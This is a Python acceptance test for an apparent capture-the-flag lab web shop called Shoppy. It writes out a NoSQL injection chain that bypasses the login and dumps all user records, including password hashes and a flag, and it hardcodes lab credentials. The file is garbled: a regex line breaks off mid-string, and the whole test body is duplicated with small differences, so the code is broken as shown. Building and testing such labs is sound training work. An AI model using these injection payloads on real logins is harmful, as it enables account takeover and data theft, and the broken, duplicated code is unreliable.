#!/usr/bin/env python3
"""HTTP acceptance tests for Shoppy's Web-only scope."""
from __future__ import annotations

import hashlib
import json
import os
import re
import sys
import urllib.error
import urllib.parse
import urllib.request
from http.cookiejar import CookieJar
from pathlib import Path


class NoRedirect(urllib.request.HTTPRedirectHandler):
    def redirect_request(self, req, fp, code, msg, headers, newurl):
        return None


def make_client(follow_redirects: bool = True):
    cj = CookieJar()
    handlers = [urllib.request.HTTPCookieProcessor(cj)]
    if not follow_redirects:
        handlers.append(NoRedirect())
    return urllib.request.build_opener(*handlers), cj


def fetch(opener, url: str, method: str = "GET", data: bytes | None = None, headers: dict | None = None):
    req = urllib.request.Request(url, data=data, method=method, headers=headers or {})
    try:
        with opener.open(req, timeout=10) as resp:
            return resp.status, dict(resp.headers), resp.read().decode("utf-8", errors="replace")
    except urllib.error.HTTPError as err:
        return err.code, dict(err.headers), err.read().decode("utf-8", errors="replace")


def main() -> None:
    base_url = os.environ.get("SHOPPY_URL", "http://127.0.0.1:18080").rstrip("/")
    manifest_path = Path(os.environ.get("MANIFEST_PATH", "labs/shoppy/flags/manifest.json"))
    release_path = Path("labs/shoppy/flags/releases/1.0.0.json")
    flag_path = Path("labs/shoppy/flags/web.txt")
    challenge_path = Path(os.environ.get("CHALLENGE_PATH", "challenges/shoppy/Shoppy 电商后台.md"))
    manifest = json.loads(manifest_path.read_text(encoding="utf-8"))
    release = json.loads(release_path.read_text(encoding="utf-8"))
    assert manifest == release, "release manifest differs from current manifest"
    assert len(manifest["flags"]) == 1 and manifest["flags"][0]["id"] == "web", "unexpected Flag scope"
    expected_flag = manifest["flags"][0]["value"]
    assert flag_path.read_text(encoding="utf-8").strip() == expected_flag, "web.txt differs from Manifest"

    challenge = challenge_path.read_text(encoding="utf-8")
    quiz_answers = re.findall(r'^answer:\s*"([^"]+)"\s*

    # Health and original public wait page.
    opener, _ = make_client()
    status, _, body = fetch(opener, f"{base_url}/healthz")
    assert status == 200 and '"mongodb":"ok"' in body.replace(" ", ""), f"healthz failed: {status} {body}"

    status, _, body = fetch(opener, f"{base_url}/")
    assert status == 200, f"GET / failed: {status}"
    assert "Shoppy Wait Page" in body and "SHOPPY" in body, "original wait page structure missing"
    assert "Shoppy beta coming soon" in body, "original wait-page copy missing"
    assert 'id="countdown"' in body, "original countdown element missing"
    assert "Notify Me" not in body and "subscriber" not in body.lower(), "invented waitlist UI remains"
    assert expected_flag not in body, "Flag leaked on public landing page"

    for asset in ("/css/shoppy.css", "/js/main.js", "/images/mountain-scene.svg"):
        st, _, _ = fetch(opener, f"{base_url}{asset}")
        assert st == 200, f"static asset {asset} failed: {st}"

    # Protected pages must not be reachable before authentication.
    no_redir, _ = make_client(follow_redirects=False)
    for protected in ("/admin", "/admin/search-users"):
        st, hdrs, _ = fetch(no_redir, f"{base_url}{protected}")
        assert st == 302 and hdrs.get("Location", "").endswith("/login"), f"{protected} should redirect to /login, got {st}"

    st, _, _ = fetch(opener, f"{base_url}/exports/export-search.json")
    assert st == 404, f"export should not exist before a user search, got {st}"

    # Normal authenticated business flow: a valid user can view the product catalogue and search one user.
    normal, _ = make_client()
    login = urllib.parse.urlencode({"username": "josh", "password": "remembermethisway"}).encode()
    st, _, body = fetch(normal, f"{base_url}/login", method="POST", data=login)
    assert st == 200 and "Products of Shoppy App" in body, "normal user login failed"
    for product in ("PC", "Smartphone", "Backpack", "Jacket", "Ventilator", "Controller"):
        assert product in body, f"missing original product: {product}"
    assert "1145$" in body and "200$" in body, "original product prices missing"
    assert "Add Pre-launch Product" not in body, "invented product management UI remains"

    st, _, body = fetch(normal, f"{base_url}/admin/search-users?username=admin")
    assert st == 200 and "Download export" in body, "normal single-user search failed"
    st, _, raw = fetch(normal, f"{base_url}/exports/export-search.json")
    assert st == 200, f"normal export failed: {st}"
    admin_export = json.loads(raw)
    assert len(admin_export) == 1 and admin_export[0]["username"] == "admin", "normal export should contain only admin"
    assert admin_export[0]["_id"] == "62db0e93d6d6a999a66ee67a", "admin ObjectId mismatch"
    assert admin_export[0]["password"] == "23c6877d9e2b564ef8b32c3a23de27b2", "original admin hash mismatch"

    # External player path: NoSQLi login bypass -> NoSQLi user search -> exported TTP Flag.
    attacker, _ = make_client()
    bypass = urllib.parse.urlencode({
        "username": "admin' || 'a'=='a",
        "password": "not-the-password",
    }).encode()
    st, _, body = fetch(attacker, f"{base_url}/login", method="POST", data=bypass)
    assert st == 200 and "Products of Shoppy App" in body, "NoSQLi authentication bypass failed"

    dump_query = urllib.parse.quote("' || '1'=='1")
    st, _, body = fetch(attacker, f"{base_url}/admin/search-users?username={dump_query}")
    assert st == 200 and "Download export" in body, f"NoSQLi user search failed: {st}"
    st, _, export_raw = fetch(attacker, f"{base_url}/exports/export-search.json")
    assert st == 200, f"failed to fetch export-search.json: {st}"
    exported = json.loads(export_raw)
    assert len(exported) == 2, f"expected 2 user records, got {len(exported)}"

    by_user = {user["username"]: user for user in exported}
    assert set(by_user) == {"admin", "josh"}, "exported usernames differ from original Shoppy data"
    assert by_user["josh"]["_id"] == "62db0e93d6d6a999a66ee67b", "josh ObjectId mismatch"
    assert by_user["josh"]["password"] == hashlib.md5(b"remembermethisway").hexdigest(), "josh MD5 hash mismatch"
    assert expected_flag in by_user["josh"].get("notes", ""), "TTP Flag missing from exported josh record"

    print("ALL_SHOPPY_HTTP_TESTS_PASSED")


if __name__ == "__main__":
    try:
        main()
    except AssertionError as exc:
        print(f"TEST_FAILED: {exc}", file=sys.stderr)
        sys.exit(1)
, challenge, flags=re.MULTILINE)
    assert quiz_answers.count(expected_flag) == 1, "Challenge Flag answer does not match Manifest exactly once"
    assert "TTP{default" not in challenge, "placeholder Flag remains in Challenge"

    # Health and original public wait page.
    opener, _ = make_client()
    status, _, body = fetch(opener, f"{base_url}/healthz")
    assert status == 200 and '"mongodb":"ok"' in body.replace(" ", ""), f"healthz failed: {status} {body}"

    status, _, body = fetch(opener, f"{base_url}/")
    assert status == 200, f"GET / failed: {status}"
    assert "Shoppy Wait Page" in body and "SHOPPY" in body, "original wait page structure missing"
    assert "Shoppy beta coming soon" in body, "original wait-page copy missing"
    assert "Notify Me" not in body and "subscriber" not in body.lower(), "invented waitlist UI remains"
    assert expected_flag not in body, "Flag leaked on public landing page"

    for asset in ("/css/shoppy.css", "/js/main.js"):
        st, _, _ = fetch(opener, f"{base_url}{asset}")
        assert st == 200, f"static asset {asset} failed: {st}"

    # Protected pages must not be reachable before authentication.
    no_redir, _ = make_client(follow_redirects=False)
    for protected in ("/admin", "/admin/search-users"):
        st, hdrs, _ = fetch(no_redir, f"{base_url}{protected}")
        assert st == 302 and hdrs.get("Location", "").endswith("/login"), f"{protected} should redirect to /login, got {st}"

    st, _, _ = fetch(opener, f"{base_url}/exports/export-search.json")
    assert st == 404, f"export should not exist before a user search, got {st}"

    # Normal authenticated business flow: a valid user can view the product catalogue and search one user.
    normal, _ = make_client()
    login = urllib.parse.urlencode({"username": "josh", "password": "remembermethisway"}).encode()
    st, _, body = fetch(normal, f"{base_url}/login", method="POST", data=login)
    assert st == 200 and "Products of Shoppy App" in body, "normal user login failed"
    for product in ("PC", "Smartphone", "Backpack", "Jacket", "Ventilator", "Controller"):
        assert product in body, f"missing original product: {product}"
    assert "1145$" in body and "200$" in body, "original product prices missing"
    assert "Add Pre-launch Product" not in body, "invented product management UI remains"

    st, _, body = fetch(normal, f"{base_url}/admin/search-users?username=admin")
    assert st == 200 and "Download export" in body, "normal single-user search failed"
    st, _, raw = fetch(normal, f"{base_url}/exports/export-search.json")
    assert st == 200, f"normal export failed: {st}"
    admin_export = json.loads(raw)
    assert len(admin_export) == 1 and admin_export[0]["username"] == "admin", "normal export should contain only admin"
    assert admin_export[0]["password"] == "23c6877d9e2b564ef8b32c3a23de27b2", "original admin hash mismatch"

    # External player path: NoSQLi login bypass -> NoSQLi user search -> exported TTP Flag.
    attacker, _ = make_client()
    bypass = urllib.parse.urlencode({
        "username": "admin' || 'a'=='a",
        "password": "not-the-password",
    }).encode()
    st, _, body = fetch(attacker, f"{base_url}/login", method="POST", data=bypass)
    assert st == 200 and "Products of Shoppy App" in body, "NoSQLi authentication bypass failed"

    dump_query = urllib.parse.quote("' || '1'=='1")
    st, _, body = fetch(attacker, f"{base_url}/admin/search-users?username={dump_query}")
    assert st == 200 and "Download export" in body, f"NoSQLi user search failed: {st}"
    st, _, export_raw = fetch(attacker, f"{base_url}/exports/export-search.json")
    assert st == 200, f"failed to fetch export-search.json: {st}"
    exported = json.loads(export_raw)
    assert len(exported) == 2, f"expected 2 user records, got {len(exported)}"

    by_user = {user["username"]: user for user in exported}
    assert set(by_user) == {"admin", "josh"}, "exported usernames differ from original Shoppy data"
    assert by_user["josh"]["password"] == hashlib.md5(b"remembermethisway").hexdigest(), "josh MD5 hash mismatch"
    assert expected_flag in by_user["josh"].get("notes", ""), "TTP Flag missing from exported josh record"

    print("ALL_SHOPPY_HTTP_TESTS_PASSED")


if __name__ == "__main__":
    try:
        main()
    except AssertionError as exc:
        print(f"TEST_FAILED: {exc}", file=sys.stderr)
        sys.exit(1)
